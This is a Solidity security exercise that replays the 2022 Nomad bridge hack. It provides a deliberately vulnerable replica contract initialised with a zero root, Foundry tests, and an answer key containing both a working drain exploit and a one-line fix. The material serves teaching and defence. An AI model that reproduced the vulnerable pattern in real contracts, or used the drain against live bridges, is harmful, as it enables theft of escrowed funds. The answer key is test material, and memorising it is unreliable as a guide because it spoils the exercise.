# Problem 1327: Nomad Bridge Replay: The Zero Root That Proved Every Message

- **Difficulty:** Medium
- **Topics:** incident replay, bridge message verification, Merkle proofs, `mapping` default values, initialisation bugs, exploit and fix tests in Foundry
- **Source:** Original · [Immunefi: Hack Analysis: Nomad Bridge, August 2022](https://immunefi.com/blog/bug-fix-reviews/hack-analysis-nomad-bridge-august-2022/), [Rekt: Nomad](https://rekt.news/nomad-rekt/), [Solidity: mapping types](https://docs.soliditylang.org/en/latest/types.html#mapping-types)

## Real-world context

**From interviews:** a take-home challenge that tells the candidate to "Look through DeFi exploits within the last 18 months", pick one, and build a proof of concept together with a tool that prevents it ([Olympix take-home (exploit + PoC)](https://github.com/HenryLodge/Olympix-Take-Home)).

Rebuilding a known incident as an exploit test that passes and a fix test that fails the same attack is the
standard way to show that you understand a root cause, and an honest-flow test shows that the patch did not
break the product.

## Problem

On 1 August 2022 the Nomad token bridge lost about 190 million USD within a few hours. A routine upgrade
had initialised the `Replica` contract on the destination chain with `0x00` as its committed root, and the
initialiser pre-approves that root (`confirmAt[committedRoot] = 1`). `process` accepts a message when
`acceptableRoot(messages[messageHash])` is true, and `messages` is a `mapping`: a message that was never
proven reads as `0x00`. Zero had become a confirmed root, so every message looked proven. The first
attacker's transaction was copied by many others who only swapped in their own recipient address. Amounts
and code below are simplified; the root cause is the real one.

`ReplicaVulnerable1327` (given) holds the bridge's escrowed tokens and releases them when a message is
processed. A message is `abi.encode(uint32 destination, uint32 nonce, address recipient, uint256 amount)`;
its hash is `keccak256(message)`. The replica works like this:

- The constructor stands for the upgrade's initialiser: it sets `confirmAt[committedRoot] = 1`.
- `update(newRoot)` (updater only) sets `confirmAt[newRoot] = block.timestamp + optimisticSeconds`.
- `acceptableRoot(root)`: `1` (legacy proven) is acceptable, `2` (legacy processed) is not; otherwise the
  root is acceptable once `confirmAt[root]` is non-zero and `block.timestamp >= confirmAt[root]`.
- `prove(leaf, proof, index)` rebuilds the root of a depth-2 Merkle tree and, if that root is acceptable,
  stores it in `messages[leaf]`.
- `process(message)` reverts `WrongDestination(destination)` for a foreign domain, reverts
  `NotProven(messageHash)` unless `acceptableRoot(messages[messageHash])`, marks the message processed
  (`messages[messageHash] = 2`) and transfers `amount` tokens to `recipient`.

Do two things:

1. **Exploit.** Write `NomadAttacker1327.drain(replica, domain, recipients, amounts)`: for every index `i`
   call `replica.process` with the message `(domain, uint32(i), recipients[i], amounts[i])`. It never
   proves anything and never calls `update`. A revert of `process` must reach the caller unchanged. Run
   against `ReplicaVulnerable1327` constructed with committed root `0x00`, it empties the escrow.
2. **Fix.** `Replica1327` starts as a copy of the vulnerable replica. Make `acceptableRoot` refuse the zero
   root, so that a never-proven message is rejected even though the replica was initialised with `0x00`.
   Honest messages that were proven under a real root keep working.

## Examples

```text
escrow 1_000 tokens, committed root 0x00, optimisticSeconds 30 minutes
drain(vulnerable, domain, [mallory], [1_000])
  -> process(domain, 0, mallory, 1_000) succeeds without any proof; mallory holds 1_000, escrow 0
drain(vulnerable, domain, [a, b, c], [600, 250, 150])  -> three copycats split the escrow: 600 / 250 / 150
the same drain a second time                            -> revert NotProven(keccak256(message 0))
                                                           because message 0 is now marked processed
the same drain against a replica whose committed root is a real hash
                                                        -> revert NotProven(keccak256(message 0))
fixed replica, committed root 0x00: acceptableRoot(0x00) -> false, the drain reverts NotProven(...)
fixed replica: update(root), prove(leaf, proof, 2) is false before 30 minutes and true after;
               process(message 2) then pays the recipient exactly once
```

## Constraints

- `recipients` and `amounts` have the same length; amounts in the tests stay below 2^96.
- Do not change the constructor, `update`, `prove` or `process` of `Replica1327`, only `acceptableRoot`.

## Hints

1. Which value does `messages[hash]` hold for a hash nobody ever proved, and what does `confirmAt` say
   about that value?
2. A copycat cannot replay a message: after `process` the message is marked `2`. Change the nonce or the
   recipient and the message is new.
3. The fix is a single early `return false` for one specific root value.

## Starter code

Write your code in [`solidity/src/practice/p1327_nomad_zero_root_replay.sol`](../solidity/src/practice/p1327_nomad_zero_root_replay.sol) (replace every `revert("Write your solution here");`, keep the tests unchanged), then run:

```bash
cd solidity
forge test --match-path src/practice/p1327_nomad_zero_root_replay.sol -vv
```

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test} from "forge-std/Test.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

contract MockToken1327 is ERC20 {
    constructor() ERC20("Bridged Token", "BT") {}

    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }
}

interface IReplica1327 {
    function process(bytes calldata message) external;
}

/// Given: the replica as the upgrade left it. The constructor stands for the upgrade's initialiser and
/// pre-approves whatever committed root it receives.
contract ReplicaVulnerable1327 is IReplica1327 {
    error NotUpdater(address caller);
    error WrongDestination(uint32 destination);
    error NotProven(bytes32 messageHash);

    bytes32 internal constant LEGACY_STATUS_PROVEN = bytes32(uint256(1));
    bytes32 internal constant LEGACY_STATUS_PROCESSED = bytes32(uint256(2));

    IERC20 public immutable token;
    uint32 public immutable localDomain;
    uint256 public immutable optimisticSeconds;
    address public immutable updater;

    /// root => timestamp from which the root is accepted (0 means unknown root)
    mapping(bytes32 root => uint256) public confirmAt;
    /// message hash => root it was proven against, or a legacy status (0 means never proven)
    mapping(bytes32 messageHash => bytes32) public messages;

    constructor(
        IERC20 token_,
        uint32 localDomain_,
        bytes32 committedRoot,
        uint256 optimisticSeconds_,
        address updater_
    ) {
        token = token_;
        localDomain = localDomain_;
        optimisticSeconds = optimisticSeconds_;
        updater = updater_;
        // pre-approve the committed root
        confirmAt[committedRoot] = 1;
    }

    function update(bytes32 newRoot) external {
        if (msg.sender != updater) revert NotUpdater(msg.sender);
        confirmAt[newRoot] = block.timestamp + optimisticSeconds;
    }

    function acceptableRoot(bytes32 root) public view returns (bool) {
        if (root == LEGACY_STATUS_PROVEN) return true;
        if (root == LEGACY_STATUS_PROCESSED) return false;
        uint256 time = confirmAt[root];
        if (time == 0) return false;
        return block.timestamp >= time;
    }

    function prove(bytes32 leaf, bytes32[2] calldata proof, uint256 index) external returns (bool) {
        bytes32 node = leaf;
        for (uint256 i = 0; i < 2; i++) {
            if ((index >> i) & 1 == 1) {
                node = keccak256(abi.encodePacked(proof[i], node));
            } else {
                node = keccak256(abi.encodePacked(node, proof[i]));
            }
        }
        if (!acceptableRoot(node)) return false;
        messages[leaf] = node;
        return true;
    }

    function process(bytes calldata message) external {
        (uint32 destination,, address recipient, uint256 amount) =
            abi.decode(message, (uint32, uint32, address, uint256));
        if (destination != localDomain) revert WrongDestination(destination);
        bytes32 messageHash = keccak256(message);
        if (!acceptableRoot(messages[messageHash])) revert NotProven(messageHash);
        messages[messageHash] = LEGACY_STATUS_PROCESSED;
        token.transfer(recipient, amount);
    }
}

/// The fix: the same replica, but a zero root is never acceptable.
contract Replica1327 is IReplica1327 {
    error NotUpdater(address caller);
    error WrongDestination(uint32 destination);
    error NotProven(bytes32 messageHash);

    bytes32 internal constant LEGACY_STATUS_PROVEN = bytes32(uint256(1));
    bytes32 internal constant LEGACY_STATUS_PROCESSED = bytes32(uint256(2));

    IERC20 public immutable token;
    uint32 public immutable localDomain;
    uint256 public immutable optimisticSeconds;
    address public immutable updater;

    /// root => timestamp from which the root is accepted (0 means unknown root)
    mapping(bytes32 root => uint256) public confirmAt;
    /// message hash => root it was proven against, or a legacy status (0 means never proven)
    mapping(bytes32 messageHash => bytes32) public messages;

    constructor(
        IERC20 token_,
        uint32 localDomain_,
        bytes32 committedRoot,
        uint256 optimisticSeconds_,
        address updater_
    ) {
        token = token_;
        localDomain = localDomain_;
        optimisticSeconds = optimisticSeconds_;
        updater = updater_;
        // pre-approve the committed root
        confirmAt[committedRoot] = 1;
    }

    function update(bytes32 newRoot) external {
        if (msg.sender != updater) revert NotUpdater(msg.sender);
        confirmAt[newRoot] = block.timestamp + optimisticSeconds;
    }

    function acceptableRoot(bytes32 root) public view returns (bool) {
        if (root == LEGACY_STATUS_PROVEN) return true;
        if (root == LEGACY_STATUS_PROCESSED) return false;
        uint256 time = confirmAt[root];
        if (time == 0) return false;
        return block.timestamp >= time;
    }

    function prove(bytes32 leaf, bytes32[2] calldata proof, uint256 index) external returns (bool) {
        bytes32 node = leaf;
        for (uint256 i = 0; i < 2; i++) {
            if ((index >> i) & 1 == 1) {
                node = keccak256(abi.encodePacked(proof[i], node));
            } else {
                node = keccak256(abi.encodePacked(node, proof[i]));
            }
        }
        if (!acceptableRoot(node)) return false;
        messages[leaf] = node;
        return true;
    }

    function process(bytes calldata message) external {
        (uint32 destination,, address recipient, uint256 amount) =
            abi.decode(message, (uint32, uint32, address, uint256));
        if (destination != localDomain) revert WrongDestination(destination);
        bytes32 messageHash = keccak256(message);
        if (!acceptableRoot(messages[messageHash])) revert NotProven(messageHash);
        messages[messageHash] = LEGACY_STATUS_PROCESSED;
        token.transfer(recipient, amount);
    }
}

/// The exploit: processes messages that nobody ever proved.
contract NomadAttacker1327 {
    function drain(IReplica1327 replica, uint32 domain, address[] calldata recipients, uint256[] calldata amounts)
        external
    {
        revert("Write your solution here");
    }
}
```

## Tests

<details>
<summary>Show the tests used to check your solution</summary>

```solidity
contract NomadReplayTest1327 is Test {
    uint32 internal constant DOMAIN = 1000;
    bytes32 internal constant GENESIS_ROOT = keccak256("genesis root");

    MockToken1327 internal token;
    NomadAttacker1327 internal attacker;
    ReplicaVulnerable1327 internal vulnerable; // initialised with the zero root, as in the incident
    ReplicaVulnerable1327 internal sane; // vulnerable code, but initialised with a real root
    Replica1327 internal fixedReplica; // the fix, still initialised with the zero root
    address internal updater = makeAddr("updater");
    address internal mallory = makeAddr("mallory");
    address internal copycat1 = makeAddr("copycat1");
    address internal copycat2 = makeAddr("copycat2");

    function setUp() public {
        token = new MockToken1327();
        attacker = new NomadAttacker1327();
        vulnerable = new ReplicaVulnerable1327(token, DOMAIN, bytes32(0), 30 minutes, updater);
        sane = new ReplicaVulnerable1327(token, DOMAIN, GENESIS_ROOT, 30 minutes, updater);
        fixedReplica = new Replica1327(token, DOMAIN, bytes32(0), 30 minutes, updater);
        token.mint(address(vulnerable), 1_000 ether);
        token.mint(address(sane), 1_000 ether);
        token.mint(address(fixedReplica), 1_000 ether);
    }

    function _message(uint32 nonce, address to, uint256 amount) internal pure returns (bytes memory) {
        return abi.encode(DOMAIN, nonce, to, amount);
    }

    function _one(address to, uint256 amount) internal pure returns (address[] memory a, uint256[] memory v) {
        a = new address[](1);
        v = new uint256[](1);
        a[0] = to;
        v[0] = amount;
    }

    function _notProven(bytes memory message) internal pure returns (bytes memory) {
        return abi.encodeWithSelector(Replica1327.NotProven.selector, keccak256(message));
    }

    function test_zero_is_a_confirmed_root_only_after_the_bad_initialisation() public view {
        assertTrue(vulnerable.acceptableRoot(bytes32(0)));
        assertFalse(sane.acceptableRoot(bytes32(0)));
        assertFalse(fixedReplica.acceptableRoot(bytes32(0)));
        assertEq(fixedReplica.confirmAt(bytes32(0)), 1); // the bad initialisation is still there
    }

    function test_unproven_message_empties_the_vulnerable_replica() public {
        (address[] memory to, uint256[] memory amounts) = _one(mallory, 1_000 ether);
        attacker.drain(vulnerable, DOMAIN, to, amounts);

        assertEq(token.balanceOf(mallory), 1_000 ether);
        assertEq(token.balanceOf(address(vulnerable)), 0);
        bytes32 hash = keccak256(_message(0, mallory, 1_000 ether));
        assertEq(vulnerable.messages(hash), bytes32(uint256(2)));
    }

    function test_copycats_split_the_escrow_and_a_replayed_message_is_refused() public {
        address[] memory to = new address[](3);
        to[0] = mallory;
        to[1] = copycat1;
        to[2] = copycat2;
        uint256[] memory amounts = new uint256[](3);
        amounts[0] = 600 ether;
        amounts[1] = 250 ether;
        amounts[2] = 150 ether;
        attacker.drain(vulnerable, DOMAIN, to, amounts);

        assertEq(token.balanceOf(mallory), 600 ether);
        assertEq(token.balanceOf(copycat1), 250 ether);
        assertEq(token.balanceOf(copycat2), 150 ether);
        assertEq(token.balanceOf(address(vulnerable)), 0);

        // message 0 is now marked processed, so the same call cannot be repeated
        vm.expectRevert(_notProven(_message(0, mallory, 600 ether)));
        attacker.drain(vulnerable, DOMAIN, to, amounts);
    }

    function test_the_same_attack_fails_when_the_committed_root_is_a_real_root() public {
        (address[] memory to, uint256[] memory amounts) = _one(mallory, 1_000 ether);
        vm.expectRevert(_notProven(_message(0, mallory, 1_000 ether)));
        attacker.drain(sane, DOMAIN, to, amounts);
        assertEq(token.balanceOf(address(sane)), 1_000 ether);
    }

    function test_fixed_replica_rejects_unproven_messages_despite_the_zero_root() public {
        (address[] memory to, uint256[] memory amounts) = _one(mallory, 1_000 ether);
        vm.expectRevert(_notProven(_message(0, mallory, 1_000 ether)));
        attacker.drain(fixedReplica, DOMAIN, to, amounts);

        // the same message sent directly, without the attacker contract
        vm.expectRevert(_notProven(_message(7, copycat1, 1 ether)));
        fixedReplica.process(_message(7, copycat1, 1 ether));

        assertEq(token.balanceOf(address(fixedReplica)), 1_000 ether);
        assertEq(token.balanceOf(mallory), 0);
    }

    function test_honest_message_is_proven_and_paid_once_after_the_optimistic_period() public {
        address[4] memory users = [makeAddr("u0"), makeAddr("u1"), makeAddr("u2"), makeAddr("u3")];
        bytes32[4] memory leaves;
        for (uint256 i = 0; i < 4; i++) {
            leaves[i] = keccak256(_message(uint32(i), users[i], (i + 1) * 10 ether));
        }
        bytes32 left = keccak256(abi.encodePacked(leaves[0], leaves[1]));
        bytes32 right = keccak256(abi.encodePacked(leaves[2], leaves[3]));
        bytes32 root = keccak256(abi.encodePacked(left, right));
        bytes memory honest = _message(2, users[2], 30 ether);
        bytes32[2] memory proof = [leaves[3], left];

        // an unproven message is refused first (the zero root must not open the door)
        vm.expectRevert(_notProven(honest));
        fixedReplica.process(honest);

        vm.prank(updater);
        fixedReplica.update(root);
        assertFalse(fixedReplica.prove(leaves[2], proof, 2)); // still inside the 30 minute window
        skip(30 minutes);
        assertTrue(fixedReplica.prove(leaves[2], proof, 2));

        fixedReplica.process(honest);
        assertEq(token.balanceOf(users[2]), 30 ether);
        assertEq(token.balanceOf(address(fixedReplica)), 970 ether);

        vm.expectRevert(_notProven(honest));
        fixedReplica.process(honest);
    }

    function test_forged_proof_does_not_prove_a_message_even_under_a_confirmed_root() public {
        bytes32 root = keccak256("some root");
        vm.prank(updater);
        fixedReplica.update(root);
        skip(30 minutes);

        bytes memory forged = _message(0, mallory, 500 ether);
        bytes32[2] memory fakeProof = [keccak256("x"), keccak256("y")];
        assertFalse(fixedReplica.prove(keccak256(forged), fakeProof, 0));

        vm.expectRevert(_notProven(forged));
        fixedReplica.process(forged);
        assertEq(token.balanceOf(mallory), 0);
    }
}
```

</details>

## Answer

<details>
<summary>Show the answer</summary>

**Idea:** the escrow was guarded by one question, "is the root stored for this message acceptable?". The
answer for an unproven message is the default value of a mapping slot, `0x00`, and the upgrade had
confirmed exactly that value. The exploit therefore needs no proof at all: it builds messages and calls
`process`. The fix treats `bytes32(0)` as "not a root" no matter what `confirmAt` contains, so
the zero default can never pass; a stronger design also rejects a zero committed root in the initialiser
and keeps an explicit status for every message instead of overloading the default value.

**Solidity concepts:**

- Reading an unset `mapping` key returns the zero value of the type, so "missing" and "zero" are the same
  state ([mapping types](https://docs.soliditylang.org/en/latest/types.html#mapping-types)).
- `abi.encode` pads every value to a 32-byte word and `abi.decode` reads the same layout back
  ([ABI encoding functions](https://docs.soliditylang.org/en/latest/units-and-global-variables.html#abi-encoding-and-decoding-functions)).
- A high-level external call forwards the callee's revert data to the caller, which is why the exact
  `NotProven(hash)` error reaches the test ([error handling](https://docs.soliditylang.org/en/latest/control-structures.html#error-handling-assert-require-revert-and-exceptions)).
- In Foundry, `vm.expectRevert(abi.encodeWithSelector(...))` asserts the error and its arguments, and
  `skip(seconds)` moves `block.timestamp` forward
  ([expectRevert](https://getfoundry.sh/reference/cheatcodes/expect-revert)).

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test} from "forge-std/Test.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

contract MockToken1327 is ERC20 {
    constructor() ERC20("Bridged Token", "BT") {}

    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }
}

interface IReplica1327 {
    function process(bytes calldata message) external;
}

/// Given: the replica as the upgrade left it. The constructor stands for the upgrade's initialiser and
/// pre-approves whatever committed root it receives.
contract ReplicaVulnerable1327 is IReplica1327 {
    error NotUpdater(address caller);
    error WrongDestination(uint32 destination);
    error NotProven(bytes32 messageHash);

    bytes32 internal constant LEGACY_STATUS_PROVEN = bytes32(uint256(1));
    bytes32 internal constant LEGACY_STATUS_PROCESSED = bytes32(uint256(2));

    IERC20 public immutable token;
    uint32 public immutable localDomain;
    uint256 public immutable optimisticSeconds;
    address public immutable updater;

    /// root => timestamp from which the root is accepted (0 means unknown root)
    mapping(bytes32 root => uint256) public confirmAt;
    /// message hash => root it was proven against, or a legacy status (0 means never proven)
    mapping(bytes32 messageHash => bytes32) public messages;

    constructor(
        IERC20 token_,
        uint32 localDomain_,
        bytes32 committedRoot,
        uint256 optimisticSeconds_,
        address updater_
    ) {
        token = token_;
        localDomain = localDomain_;
        optimisticSeconds = optimisticSeconds_;
        updater = updater_;
        // pre-approve the committed root
        confirmAt[committedRoot] = 1;
    }

    function update(bytes32 newRoot) external {
        if (msg.sender != updater) revert NotUpdater(msg.sender);
        confirmAt[newRoot] = block.timestamp + optimisticSeconds;
    }

    function acceptableRoot(bytes32 root) public view returns (bool) {
        if (root == LEGACY_STATUS_PROVEN) return true;
        if (root == LEGACY_STATUS_PROCESSED) return false;
        uint256 time = confirmAt[root];
        if (time == 0) return false;
        return block.timestamp >= time;
    }

    function prove(bytes32 leaf, bytes32[2] calldata proof, uint256 index) external returns (bool) {
        bytes32 node = leaf;
        for (uint256 i = 0; i < 2; i++) {
            if ((index >> i) & 1 == 1) {
                node = keccak256(abi.encodePacked(proof[i], node));
            } else {
                node = keccak256(abi.encodePacked(node, proof[i]));
            }
        }
        if (!acceptableRoot(node)) return false;
        messages[leaf] = node;
        return true;
    }

    function process(bytes calldata message) external {
        (uint32 destination,, address recipient, uint256 amount) =
            abi.decode(message, (uint32, uint32, address, uint256));
        if (destination != localDomain) revert WrongDestination(destination);
        bytes32 messageHash = keccak256(message);
        if (!acceptableRoot(messages[messageHash])) revert NotProven(messageHash);
        messages[messageHash] = LEGACY_STATUS_PROCESSED;
        token.transfer(recipient, amount);
    }
}

/// The fix: the same replica, but a zero root is never acceptable.
contract Replica1327 is IReplica1327 {
    error NotUpdater(address caller);
    error WrongDestination(uint32 destination);
    error NotProven(bytes32 messageHash);

    bytes32 internal constant LEGACY_STATUS_PROVEN = bytes32(uint256(1));
    bytes32 internal constant LEGACY_STATUS_PROCESSED = bytes32(uint256(2));

    IERC20 public immutable token;
    uint32 public immutable localDomain;
    uint256 public immutable optimisticSeconds;
    address public immutable updater;

    /// root => timestamp from which the root is accepted (0 means unknown root)
    mapping(bytes32 root => uint256) public confirmAt;
    /// message hash => root it was proven against, or a legacy status (0 means never proven)
    mapping(bytes32 messageHash => bytes32) public messages;

    constructor(
        IERC20 token_,
        uint32 localDomain_,
        bytes32 committedRoot,
        uint256 optimisticSeconds_,
        address updater_
    ) {
        token = token_;
        localDomain = localDomain_;
        optimisticSeconds = optimisticSeconds_;
        updater = updater_;
        // pre-approve the committed root
        confirmAt[committedRoot] = 1;
    }

    function update(bytes32 newRoot) external {
        if (msg.sender != updater) revert NotUpdater(msg.sender);
        confirmAt[newRoot] = block.timestamp + optimisticSeconds;
    }

    function acceptableRoot(bytes32 root) public view returns (bool) {
        if (root == bytes32(0)) return false;
        if (root == LEGACY_STATUS_PROVEN) return true;
        if (root == LEGACY_STATUS_PROCESSED) return false;
        uint256 time = confirmAt[root];
        if (time == 0) return false;
        return block.timestamp >= time;
    }

    function prove(bytes32 leaf, bytes32[2] calldata proof, uint256 index) external returns (bool) {
        bytes32 node = leaf;
        for (uint256 i = 0; i < 2; i++) {
            if ((index >> i) & 1 == 1) {
                node = keccak256(abi.encodePacked(proof[i], node));
            } else {
                node = keccak256(abi.encodePacked(node, proof[i]));
            }
        }
        if (!acceptableRoot(node)) return false;
        messages[leaf] = node;
        return true;
    }

    function process(bytes calldata message) external {
        (uint32 destination,, address recipient, uint256 amount) =
            abi.decode(message, (uint32, uint32, address, uint256));
        if (destination != localDomain) revert WrongDestination(destination);
        bytes32 messageHash = keccak256(message);
        if (!acceptableRoot(messages[messageHash])) revert NotProven(messageHash);
        messages[messageHash] = LEGACY_STATUS_PROCESSED;
        token.transfer(recipient, amount);
    }
}

/// The exploit: processes messages that nobody ever proved.
contract NomadAttacker1327 {
    function drain(IReplica1327 replica, uint32 domain, address[] calldata recipients, uint256[] calldata amounts)
        external
    {
        for (uint256 i = 0; i < recipients.length; i++) {
            replica.process(abi.encode(domain, uint32(i), recipients[i], amounts[i]));
        }
    }
}
```

Full tested solution: [`solidity/src/solutions/p1327_nomad_zero_root_replay.sol`](../solidity/src/solutions/p1327_nomad_zero_root_replay.sol)

</details>
